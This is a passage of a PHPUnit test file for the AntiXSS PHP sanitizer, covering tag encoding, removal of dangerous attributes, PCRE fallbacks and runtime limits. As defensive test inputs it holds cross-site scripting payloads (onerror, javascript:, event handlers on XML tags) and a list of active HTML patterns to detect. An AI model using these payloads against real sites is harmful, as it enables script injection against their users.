            static::assertTrue($antiXss->isXssFound(), 'testing: ' . $before);

            // the result is stable
            static::assertSame($after, $antiXss->xss_clean($after), 'testing: ' . $after);
            static::assertFalse($antiXss->isXssFound(), 'testing: ' . $after);
        }

        // no false-positive for closed tags, for quotes that do not open a value and for text
        $testArray = [
            '<a &gt;>x</a>',
            '<b title=">">x</b>',
            '<b title=\'>\' class="x">x</b>',
            '<b title=\'> it\'s <i>',
            '<b title="\'">',
            '<b title=a">',
            '<b "x>',
            '<b ="x>',
            '<b a=>',
            '<b a= >',
            '<br/>',
            '<p>"</p>',
            '<i>5 &gt; 3</i>',
            '<![if a="]><b title="">',
            'a &gt; b',
            'a < b &gt; c',
            'a <3 b',
            // INFO: a "<" as the last char is encoded, see "testLessThanAtTheEndIsEncoded()"
            'a < ',
        ];

        foreach ($testArray as $noXss) {
            $antiXss = new AntiXSS();

            static::assertSame($noXss, $antiXss->xss_clean($noXss), 'testing: ' . $noXss);
            static::assertFalse($antiXss->isXssFound(), 'testing: ' . $noXss);
        }

        // "addDoNotCloseHtmlTags()" is still respected
        $antiXss = new AntiXSS();
        $antiXss->addDoNotCloseHtmlTags(['b']);
        static::assertSame('<b title=">', $antiXss->xss_clean('<b title=">'));
        static::assertSame('&lt;i title=">', $antiXss->xss_clean('<i title=">'));

        // only the returned string is checked, not the nested clean of an attribute value (its "%3E" is kept)
        static::assertSame('<p title=\'&lt;b %3E\'>z</p>', (new AntiXSS())->xss_clean('<p title=\'<b %3E\'>z</p>'));
    }

    /**
     * The evil attributes with a quoted value are removed in one pass, every name is found once (the old regex
     * "(.*)(<[^>]+(?<!\p{L}))(?:evil)...(.*)" removed only the last match per call, and without a match it needed the
     * whole "pcre.backtrack_limit" for a long run of "<" without ">": ~0.25 s per distinct attribute value).
     */
    public function testQuotedEvilAttributesInTagsAreRemovedInOnePass()
    {
        $method = new \ReflectionMethod(AntiXSS::class, '_remove_quoted_evil_attributes_in_tags');
        $method->setAccessible(true);
        $antiXss = new AntiXSS();

        // init the regex cache
        $init = new \ReflectionMethod(AntiXSS::class, '_remove_evil_attributes');
        $init->setAccessible(true);
        static::assertSame('<b >', $init->invoke($antiXss, '<b srcdoc="x">'));

        foreach (
            [
                '<a srcdoc="x">'                    => ['<a >', 1],
                '<a srcdoc = \'x\' formaction="y">' => ['<a  >', 2],
                '<a srcdoc="x>y" b>'                => ['<a  b>', 1],
                '<a<srcdoc="x">'                    => ['<a<>', 1],
                '<a srcdoc="<b srcdoc=\'1\'>">'     => ['<a >', 1],
                // at least one char between "<" and the name, no ">" in between, no letter in front of the name
                '<srcdoc="x">'           => ['<srcdoc="x">', 0],
                'x srcdoc="y"'           => ['x srcdoc="y"', 0],
                '<a b>srcdoc="x"'        => ['<a b>srcdoc="x"', 0],
                '<a title=">" srcdoc=""' => ['<a title=">" srcdoc=""', 0],
                '<a xsrcdoc="x">'        => ['<a xsrcdoc="x">', 0],
                // no quoted value
                '<a srcdoc=x>'   => ['<a srcdoc=x>', 0],
                '<a srcdoc="x>'  => ['<a srcdoc="x>', 0],
            ] as $input => $expected
        ) {
            $count = 0;
            static::assertSame($expected[0], $method->invokeArgs($antiXss, [$input, &$count]), 'testing: ' . $input);
            static::assertSame($expected[1], $count, 'testing: ' . $input);
        }

        // runtime: many distinct attribute values (each is cleaned with a nested call) with a long run of "<" without
        // ">" and an evil name without a quoted value (the old regex: ~10 s, found by the fuzz test "FuzzTest")
        $input = '';
        for ($i = 0; $i < 40; ++$i) {
            $input .= '<b title="' . $i . \str_repeat('  %3C', 2000) . 'srcdoc= x">y</b>';
        }
        $expected = (new AntiXSS())->xss_clean($input);
        $result = $this->cleanInSeparateProcessWithoutCoverage($input);
        static::assertSame($expected, $result['output']);
        static::assertLessThan(5.0, $result['duration']);
    }

    /**
     * The open html-tags are found with the states of the HTML tokenizer, from every "<" or "</" + ASCII letter,
     * and the bogus comments ("<!", "<?" and "</" + no ASCII letter) that are not closed.
     */
    public function testEveryPossibleOpenHtmlTagIsFound()
    {
        $method = new \ReflectionMethod(AntiXSS::class, '_encode_open_html_tags');
        $method->setAccessible(true);
        $antiXss = new AntiXSS();

        $testArray = [
            // first char of the tag name: ASCII letters only, also the boundaries "A", "Z", "a", "z"
            '<A '  => '&lt;A ',
            '<Z '  => '&lt;Z ',
            '<a '  => '&lt;a ',
            '<z '  => '&lt;z ',
            '<a'   => '&lt;a',
            '</a ' => '&lt;/a ',
            '</Z'  => '&lt;/Z',
            '<@ '  => '<@ ',
            '<[ '  => '<[ ',
            '<` '  => '<` ',
            '<{ '  => '<{ ',
            '<1 '  => '<1 ',
            '<ä '  => '<ä ',
            '< a'  => '< a',
            '<'    => '<',
            // "<!", "<?" and "</" + no ASCII letter: a bogus comment (or a comment / CDATA section), that ends at the
            // next ">" (also "</" at the end, because the page continues behind it)
            '</1 '            => '&lt;/1 ',
            '</ a'            => '&lt;/ a',
            '</'              => '&lt;/',
            '</>'             => '</>',
            '</ a>'           => '</ a>',
            '<!'              => '&lt;!',
            '<?x'             => '&lt;?x',
            '<?x?>'           => '<?x?>',
            '<![x&gt;'        => '&lt;![x&gt;',
            '<![endif]>'      => '<![endif]>',
            '<![x <![y >'     => '<![x <![y >',
            '<![x> <![y'      => '<![x> &lt;![y',
            '<!DOCTYPE x'     => '&lt;!DOCTYPE x',
            '<!-- x >'        => '&lt;!-- x >',
            '<!-- x -->'      => '<!-- x -->',
            '<!-- x --!>'     => '<!-- x --!>',
            '<!-->'           => '<!-->',
            '<!--->'          => '<!--->',
            '<!--!>'          => '&lt;!--!>',
            '<!---!>'         => '&lt;!---!>',
            '<!----!>'        => '<!----!>',
            '<![CDATA[x>'     => '&lt;![CDATA[x>',
            '<![CDATA[x]]>'   => '<![CDATA[x]]>',
            '<![CDATA[]]>'    => '<![CDATA[]]>',
            '<![CDATA[]]'     => '&lt;![CDATA[]]',
            // the end of the tag name, "/" and whitespace between the attributes
            '<b>'    => '<b>',
            '<b/>'   => '<b/>',
            '<b / >' => '<b / >',
            '<b/'    => '&lt;b/',
            '<b//'   => '&lt;b//',
            '<b  '   => '&lt;b  ',
            // attribute names (the first char can be "=") and missing values
            '<b a=>'  => '<b a=>',
            '<b a= >' => '<b a= >',
            '<b =a>'  => '<b =a>',
            '<b =">'  => '<b =">',
            '<b /=">' => '<b /=">',
            '<b a='   => '&lt;b a=',
            '<b a ='  => '&lt;b a =',
            '<b ==a'  => '&lt;b ==a',
            // unquoted values end at whitespace or ">" (not at "/" or a quote)
            '<b a=x/>'  => '<b a=x/>',
            '<b a=x"y>' => '<b a=x"y>',
            '<b a=x/ '  => '&lt;b a=x/ ',
            // quoted values end at the same quote, a ">" is a part of the value
            '<b a="">'           => '<b a="">',
            '<b a=\'x"\'>'       => '<b a=\'x"\'>',
            "<b\ta\n=\f'\r'>"    => "<b\ta\n=\f'\r'>",
            '<b a=""/>'          => '<b a=""/>',
            '<b a="x"=\'>'       => '<b a="x"=\'>',
            '<b a="x>'           => '&lt;b a="x>',
            '<b a=\'x>'          => '&lt;b a=\'x>',
            "<b\ta\n=\f'\r>"     => "&lt;b\ta\n=\f'\r>",
            '<b a = "'           => '&lt;b a = "',
            '<b a=""'            => '&lt;b a=""',
            '<b a=""b'           => '&lt;b a=""b',
            '<b a="1"><i>x</i>'  => '<b a="1"><i>x</i>',
            '<b a="1"><i>x</i'   => '<b a="1"><i>x&lt;/i',
            // a start inside of an already scanned tag name has the same tag name end
            '<b<b<b >' => '<b<b<b >',
            '<b<b<b '  => '&lt;b&lt;b&lt;b ',
            '<b</b >'  => '<b</b >',
            '<b</b '   => '&lt;b&lt;/b ',
            // a scan that reaches a position of an earlier scan has its result: closed ...
            '<a <b <c >'                => '<a <b <c >',
            '<a x=\'<b y="<c >" \'>'    => '<a x=\'<b y="<c >" \'>',
            // ... or open
            '<a <b <c '                 => '&lt;a &lt;b &lt;c ',
            '<a <b <c >  <d <e '        => '<a <b <c >  &lt;d &lt;e ',
            '<a x=\'<b y="<c >" \''     => '&lt;a x=\'&lt;b y="<c >" \'',
            // the tags inside of an open tag can be closed and the other way around
            '<a x=\'<b>\' <c y="'       => '&lt;a x=\'<b>\' &lt;c y="',
            '<b a=\'><i title=">\'>'    => '<b a=\'>&lt;i title=">\'>',
        ];

        foreach ($testArray as $before => $after) {
            static::assertSame($after, $method->invoke($antiXss, $before), 'testing: ' . $before);
        }

        // runtime: many tags with the same rest are scanned once (one scan per tag would be quadratic)
        static::assertSame(\str_repeat('<b ', 100000) . '>', $method->invoke($antiXss, \str_repeat('<b ', 100000) . '>'));
        static::assertSame(\str_repeat('&lt;b ', 100000), $method->invoke($antiXss, \str_repeat('<b ', 100000)));
        static::assertSame(\str_repeat('<b', 100000) . '>', $method->invoke($antiXss, \str_repeat('<b', 100000) . '>'));
        static::assertSame(\str_repeat('&lt;b', 100000), $method->invoke($antiXss, \str_repeat('<b', 100000)));

        // scan budget: every "<b" starts a tag with the same unquoted value up to the ">", so all tags are closed ...
        $input = \str_repeat('<b/a=', 10) . '>';
        static::assertSame($input, $method->invoke($antiXss, $input));

        // ... but if the budget is exceeded, every "<" from there on is encoded ("fail closed")
        $input = \str_repeat('<b/a=', 20000) . '>';
        $output = $method->invoke($antiXss, $input);
        static::assertSame($input, \str_replace('&lt;', '<', $output));
        static::assertSame(\str_repeat('&lt;b/a=', 19990) . '>', \substr($output, -(19990 * 8 + 1)));

        // "addDoNotCloseHtmlTags()"
        $antiXss->addDoNotCloseHtmlTags(['b', 'o:p']);
        static::assertSame('<b &lt;i <o:p &lt;o:px </b &lt;bb', $method->invoke($antiXss, '<b <i <o:p <o:px </b <bb'));
    }

    public function testEventHandlersOnXmlTagNamesWithoutAsciiLetterStart()
    {
        // XHTML pages: the XML parser starts a tag at "<" + any name start char, not only at "<" + ASCII letter
        $payloads = [
            '<é:p xmlns:é="http://www.w3.org/1999/xhtml" ongesturestart="print()">x</é:p>' => '<é:p xmlns:é="http://www.w3.org/1999/xhtml" >x</é:p>',
            '<é ongesturestart="print()">x</é>'                                            => '<é >x</é>',
            '<日本 onwebkitmouseforcewillbegin="print()">x</日本>'                           => '<日本 >x</日本>',
            '<:p ongesturestart="print()">x</:p>'                                          => '<:p >x</:p>',
            '<_ ongesturestart="print()">x</_>'                                            => '&lt;_ &gt;x&lt;/_&gt;',
        ];

        foreach ($payloads as $payload => $expected) {
            $antiXss = new AntiXSS();
            static::assertSame($expected, $antiXss->xss_clean($payload), $payload);
            static::assertTrue($antiXss->isXssFound(), $payload);
        }

        // Only attribute names are matched: harmless attributes of such a tag are unchanged
        $harmless = '<é data-ongesturestart="1" title="ongesturestart=2">x</é>';
        $antiXss = new AntiXSS();
        static::assertSame($harmless, $antiXss->xss_clean($harmless));
        static::assertFalse($antiXss->isXssFound());
    }

    /**
     * The fallbacks that only run if PCRE fails (e.g. "pcre.backtrack_limit" exhausted): the result must be the
     * fail-closed one, and the style-attribute fallback must keep the tag in front of the removed attribute.
     */
    public function testPcreFailureFallbacksOfStyleRemovalAndNaughtyJavascript()
    {
        $originalJit = \ini_get('pcre.jit');
        $originalBacktrackLimit = \ini_get('pcre.backtrack_limit');

        try {
            $antiXss = new AntiXSS();
            $antiXss->setReplacement('[R]');

            // the one-pass regex for the style-attributes needs more steps than the limit in this long tag, the
            // fallback regex removes the attribute (and the next pass fails, so the string is neutralized)
            \ini_set('pcre.jit', '1');
            \ini_set('pcre.backtrack_limit', '1000');
            $before = '<b ' . \str_repeat('x', 5000) . ' style="a" title="t">y</b>';
            static::assertSame(
                '&lt;b ' . \str_repeat('x', 5000) . ' [R] title=&quot;t&quot;&gt;y&lt;/b&gt;',
                $this->invokeMethod($antiXss, '_remove_evil_attributes', [$before])
            );

            // if the regex fails on the part up to the last ")", the whole string is neutralized (and the rest
            // behind the ")" is not returned alone)
            \ini_set('pcre.jit', '0');
            static::assertSame(
                '&lt;' . \str_repeat('a', 30) . 'c b) &lt;tail',
                $this->invokeMethod(
                    $antiXss,
                    '_replace_up_to_last_closing_parenthesis',
                    ['/(?:a|a)*b/', '<' . \str_repeat('a', 30) . 'c b) <tail']
                )
            );
        } finally {
            \ini_set('pcre.jit', (string) $originalJit);
            \ini_set('pcre.backtrack_limit', (string) $originalBacktrackLimit);
        }
    }

    public function testPcreFailureFallbacksOfEvilAttributeRemoval()
    {
        $originalJit = \ini_get('pcre.jit');
        $originalBacktrackLimit = \ini_get('pcre.backtrack_limit');

        $before = '<b ' . \str_repeat('x', 5000) . ' onclick=a title="t">y</b>';

        try {
            // every regex of this method (and its fallback) needs more steps than the limit in this long tag: the
            // attribute is removed by its name (fail closed), the "=a" behind it is no attribute without the name
            //
            // INFO: PHP keeps the compiled regex (with or without JIT, as "pcre.jit" was when it was compiled), so
            //       an attribute that no other test uses makes these regexes new, and they are compiled without JIT
            \ini_set('pcre.jit', '0');
            \ini_set('pcre.backtrack_limit', '300');
            $antiXss = new AntiXSS();
            $antiXss->setReplacement('[R]');
            $antiXss->addEvilAttributes(['data-pcre-fallback-test']);
            static::assertSame(
                '<b ' . \str_repeat('x', 5000) . ' [R]=a title="t">y</b>',
                $this->invokeMethod($antiXss, '_remove_evil_attributes', [$before])
            );
        } finally {
            \ini_set('pcre.jit', (string) $originalJit);
            \ini_set('pcre.backtrack_limit', (string) $originalBacktrackLimit);
        }

        // without the limit
        $antiXss = new AntiXSS();
        $antiXss->setReplacement('[R]');
        $antiXss->addEvilAttributes(['data-pcre-fallback-test']);
        static::assertSame(
            '<b ' . \str_repeat('x', 5000) . ' [R] title="t">y</b>',
            $this->invokeMethod($antiXss, '_remove_evil_attributes', [$before])
        );
    }

    public function testNeverAllowedRulesCanStillBeRemovedByTheirOldNames()
    {
        $dataRule = "([\"'])?d[\t\n\r]*+a[\t\n\r]*+t[\t\n\r]*+a\\s*:\\s*(?!image\\s*+\\/\\s*+(?!s[\t\n\r]*+v[\t\n\r]*+g))[^\1]*?base64[^\1]*?,[^\1]*?\1?";
        $srcRule = 'src\\=(?<wrapper>[\'|"]).*\\.js(?:\g{wrapper})';

        $str = 'see src="guide.js" and data:text/plain;base64,SGk=';

        $antiXss = new AntiXSS();
        static::assertSame('see  and SGk=', $antiXss->xss_clean($str));

        $antiXss = new AntiXSS();
        $antiXss->removeNeverAllowedRegex([$srcRule => '']);
        static::assertSame('see src="guide.js" and SGk=', $antiXss->xss_clean($str));

        $antiXss->removeNeverAllowedRegex([$dataRule]);
        static::assertSame($str, $antiXss->xss_clean($str));
        static::assertFalse($antiXss->isXssFound());

        // a rule that is added again with the same regex and another replacement is used as it is
        $antiXss->addNeverAllowedRegex([$srcRule => '[$1]']);
        static::assertSame('see ["] and data:text/plain;base64,SGk=', $antiXss->xss_clean($str));
    }

    public function testTheCacheOfTheNestedCallsIsReleasedAfterTheCall()
    {
        $antiXss = new AntiXSS();
        static::assertSame('<a href="#" title="&lt;img >">x</a>', $antiXss->xss_clean('<a href="#" title="<img src=x onerror=alert(1)>">x</a>'));
        static::assertTrue($antiXss->isXssFound());

        static::assertNull($this->invokeProperty($antiXss, '_cache_nested_clean'));
        static::assertNull($this->invokeProperty($antiXss, '_cache_nested_clean_bytes'));
    }

    public function testTheCacheOfTheNestedCallsIsLimitedInBytes()
    {
        $xss = '<img src=x onerror=alert(1)>';
        $antiXss = new AntiXSS();
        $xssClean = $this->invokeMethod($antiXss, '_nested_clean', [$xss]);
        static::assertTrue(\is_string($xssClean) && $xssClean !== '');

        // an entry needs 100 bytes + the bytes of the clean value ("false" for a value without XSS)
        foreach (
            [
                ['harmless', 100, false, 1],
                [$xss, 100, $xssClean, 0],
                [$xss, 100 + \strlen($xssClean), $xssClean, 1],
            ] as [$value, $bytesLeft, $expected, $expectedCount]
        ) {
            $antiXss = new AntiXSS();
            $cache = new \ArrayObject();
            $cacheBytes = new \ArrayObject(['bytes' => 8388608 - $bytesLeft]);
            foreach (['_cache_nested_clean' => $cache, '_cache_nested_clean_bytes' => $cacheBytes] as $name => $object) {
                $property = new \ReflectionProperty(AntiXSS::class, $name);
                if (\PHP_VERSION_ID < 80100) {
                    $property->setAccessible(true);
                }
                $property->setValue($antiXss, $object);
            }

            static::assertSame($expected, $this->invokeMethod($antiXss, '_nested_clean', [$value]));
            static::assertCount($expectedCount, $cache);
            static::assertSame($expectedCount === 1 ? 8388608 : 8388608 - $bytesLeft, $cacheBytes['bytes']);
        }
    }

    public function testTagsThatAreChangedAfterTheirJavascriptCheckAreNotKeptInTheCache()
    {
        // the "<video" tag is not changed by its check in the 2nd pass (so it is cached), but the removal of the
        // script-tags behind it changes it in the same pass: it is no longer in the string of the next pass
        $antiXss = new AntiXSS();
        static::assertSame('&lt;video ', $antiXss->xss_clean('<video </script>e=<A/'));
        static::assertTrue($antiXss->isXssFound());
    }

    public function testRepeatedPartsNeedLinearTime()
    {
        // repeated parts which needed (at least) quadratic runtime before 4.2.0: 4 kB of e.g. "</style=" or "onclick=</"
        // needed 2 - 8 seconds and ended in the "non-converging sanitization loop"-exception, now ~10 ms for 16 kB
        $parts = [
            '</style=',
            '<!style=',
            '<%style=',
            'style=<!',
            'style=%3C',
            'onclick=<%',
            'onclick=</',
            'xlink:href=</',
            'formaction=</',
            '<b style=',
            'style=x <b ',
            'data:',
            'data: ',
            'src="',
            '<!--',
            '<script>',
            '&lt;onclick',
            '<b title="onclick=" ',
        ];

        // a real attack behind the parts, so that it is not enough to be fast
        $attack = '"\'--></script><img src=x onerror=alert(1)>';

        $inputs = [];
        foreach ($parts as $part) {
            foreach ([16000, 128000] as $bytes) {
                $repeated = \str_repeat($part, (int) ($bytes / \strlen($part)));
                $inputs[] = $repeated;
                $inputs[] = $repeated . $attack;
            }
        }

        foreach (['1', '0'] as $jit) {
            $results = $this->cleanAllInSeparateProcessWithoutCoverage($inputs, ['pcre.jit' => $jit]);

            foreach ($parts as $i => $part) {
                foreach (['without', 'with'] as $j => $withAttack) {
                    $info = 'testing: ' . $part . ' ' . $withAttack . ' an attack, pcre.jit=' . $jit;
                    $small = $results[$i * 4 + $j];
                    $big = $results[$i * 4 + 2 + $j];

                    // 8x the input needs ~8x the time, and 64x with a quadratic runtime. Times below 4 ms count as 4 ms,
                    // because a short break of the process would be enough to fail there: so up to 96 ms for 128 kB
                    // are always ok
                    static::assertLessThan(5.0, $big['duration'], $info);
                    static::assertLessThan(24 * \max(0.004, $small['duration']), $big['duration'], $info);

                    foreach ([$small, $big] as $result) {
                        static::assertSame([], self::activeHtml($result['output']), $info);
                        if ($withAttack === 'with') {
                            static::assertTrue($result['found'], $info);
                        }
                    }
                }
            }
        }
    }

    public function testActiveHtmlIsFoundInTheUncleanedInput()
    {
        // the check of the test above itself
        foreach ([
            '<b>x</b><img src=x onerror=alert(1)>'          => ['onerror'],
            '<b style=x>x</b>'                              => ['style'],
            '<p><script>x</script></p>'                     => ['<script>'],
            '<a href="java&#10;script:alert(1)">x</a>'      => ['href=javascript:'],
            '<form><button formaction=x>x</button></form>'  => ['formaction'],
            '<a href="https://example.com/?onclick=1">x</a>' => [],
            '&lt;img onerror=alert(1)&gt; onclick=alert(1)' => [],
        ] as $html => $expected) {
            static::assertSame($expected, self::activeHtml($html), $html);
        }
    }

    /**
     * What is still active in the html, read by libxml and not by the regexes of the library.
     *
     * INFO: "tests/browser/sanitized-output.php" is a stricter check with the parsers of real browsers
     *
     * @param string $html
     *
     * @return string[]
     */
    private static function activeHtml($html): array
    {
        $document = new \DOMDocument();
        $useInternalErrors = \libxml_use_internal_errors(true);
        $document->loadHTML('<?xml encoding="UTF-8"><body><div>' . $html, \defined('LIBXML_PARSEHUGE') ? \LIBXML_PARSEHUGE : 0);
        \libxml_clear_errors();
        \libxml_use_internal_errors($useInternalErrors);

        $active = [];
        foreach ($document->getElementsByTagName('*') as $element) {
            if (\in_array(\strtolower($element->nodeName), ['script', 'style', 'iframe', 'object', 'embed', 'base', 'meta', 'link'], true)) {
                $active['<' . $element->nodeName . '>'] = true;
            }
            foreach ($element->attributes as $attribute) {
                $name = \strtolower($attribute->nodeName);
                if (\strncmp($name, 'on', 2) === 0 || \in_array($name, ['style', 'formaction', 'xlink:href', 'srcdoc'], true)) {
                    $active[$name] = true;
                }
                if (\preg_match('/^(?:javascript|vbscript):/i', (string) \preg_replace('/[\x00-\x20]+/', '', (string) $attribute->nodeValue)) === 1) {
                    $active[$name . '=javascript:'] = true;
                }
            }
        }

        return \array_keys($active);
    }

    /**
     * INFO: the tests still clean the same input in this process too, so that coverage and mutation testing see that run
     *
     * @param string $input
     *
     * @return array{duration: float, found: bool, output: string}
     *
     * @see cleanAllInSeparateProcessWithoutCoverage()
     */
    private function cleanInSeparateProcessWithoutCoverage($input)
    {
        return $this->cleanAllInSeparateProcessWithoutCoverage([$input])[0];
    }

    /**
     * Clean strings in a separate PHP process without code coverage, for a time limit: under coverage (e.g. CI
     * with "XDEBUG_MODE=coverage", above all Xdebug 2 on PHP 7.1) the loops of the filter in PHP code run many
     * times slower, so a limit measured there says nothing about the code.
     *
     * The process is killed after 60 seconds, so that an endless loop can not block the tests.
     *
     * @param string[]              $inputs
     * @param array<string, string> $iniSettings
     *
     * @return array<int, array{duration: float, found: bool, output: string}>
     */
    private function cleanAllInSeparateProcessWithoutCoverage(array $inputs, array $iniSettings = [])
    {
        $iniSettings += ['xdebug.coverage_enable' => '0', 'xdebug.default_enable' => '0', 'max_execution_time' => '0'];
        $command = 'exec ' . \escapeshellarg(\PHP_BINARY);
        foreach ($iniSettings as $name => $value) {
            $command .= ' -d ' . \escapeshellarg($name . '=' . $value);
        }

        $files = [];
        $process = null;
        try {
            foreach (['input', 'script', 'output'] as $name) {
                $files[$name] = (string) \tempnam(\sys_get_temp_dir(), 'anti_xss_' . $name . '_');
            }
            \file_put_contents($files['input'], \serialize($inputs));
            \file_put_contents(
                $files['script'],
                '<?php require ' . \var_export(\dirname(__DIR__) . '/vendor/autoload.php', true) . ';'
                // the first call also loads and compiles everything
                . 'if (count($inputs = unserialize((string) file_get_contents(' . \var_export($files['input'], true) . '))) > 1) {'
                . '(new \voku\helper\AntiXSS())->xss_clean("<b onclick=x>x</b>");'
                . '}'
                . '$results = [];'
                . 'foreach ($inputs as $input) {'
                . '$antiXss = new \voku\helper\AntiXSS();'
                . '$start = microtime(true);'
                . '$output = $antiXss->xss_clean($input);'
                . '$duration = microtime(true) - $start;'
                . '$results[] = ["duration" => $duration, "found" => $antiXss->isXssFound() === true, "output" => $output];'
                . '}'
                . 'echo "\n", base64_encode(serialize($results));'
            );

            $process = \proc_open(
                $command . ' ' . \escapeshellarg($files['script']),
                [0 => ['file', '/dev/null', 'r'], 1 => ['file', $files['output'], 'w'], 2 => ['file', $files['output'], 'a']],
                $pipes,
                null,
                ['XDEBUG_MODE' => 'off'] + \getenv()
            );
            if (!\is_resource($process)) {
                static::fail('the process was not started');
            }

            $end = \microtime(true) + 60;
            while (($status = \proc_get_status($process))['running'] && \microtime(true) < $end) {
                \usleep(5000);
            }
            if ($status['running']) {
                \proc_terminate($process, 9);
                static::fail('killed after 60 seconds, testing: ' . \substr($inputs[0], 0, 100));
            }

            $output = (string) \file_get_contents($files['output']);
        } finally {
            if (\is_resource($process)) {
                \proc_close($process);
            }
            foreach ($files as $file) {
                \unlink($file);
            }
        }

        static::assertSame(0, $status['exitcode'], $output);
        $lines = \explode("\n", $output);
        $results = \unserialize((string) \base64_decode((string) \end($lines), true), ['allowed_classes' => false]);
        if (!\is_array($results)) {
            static::fail($output);
        }

        return $results;
    }
}
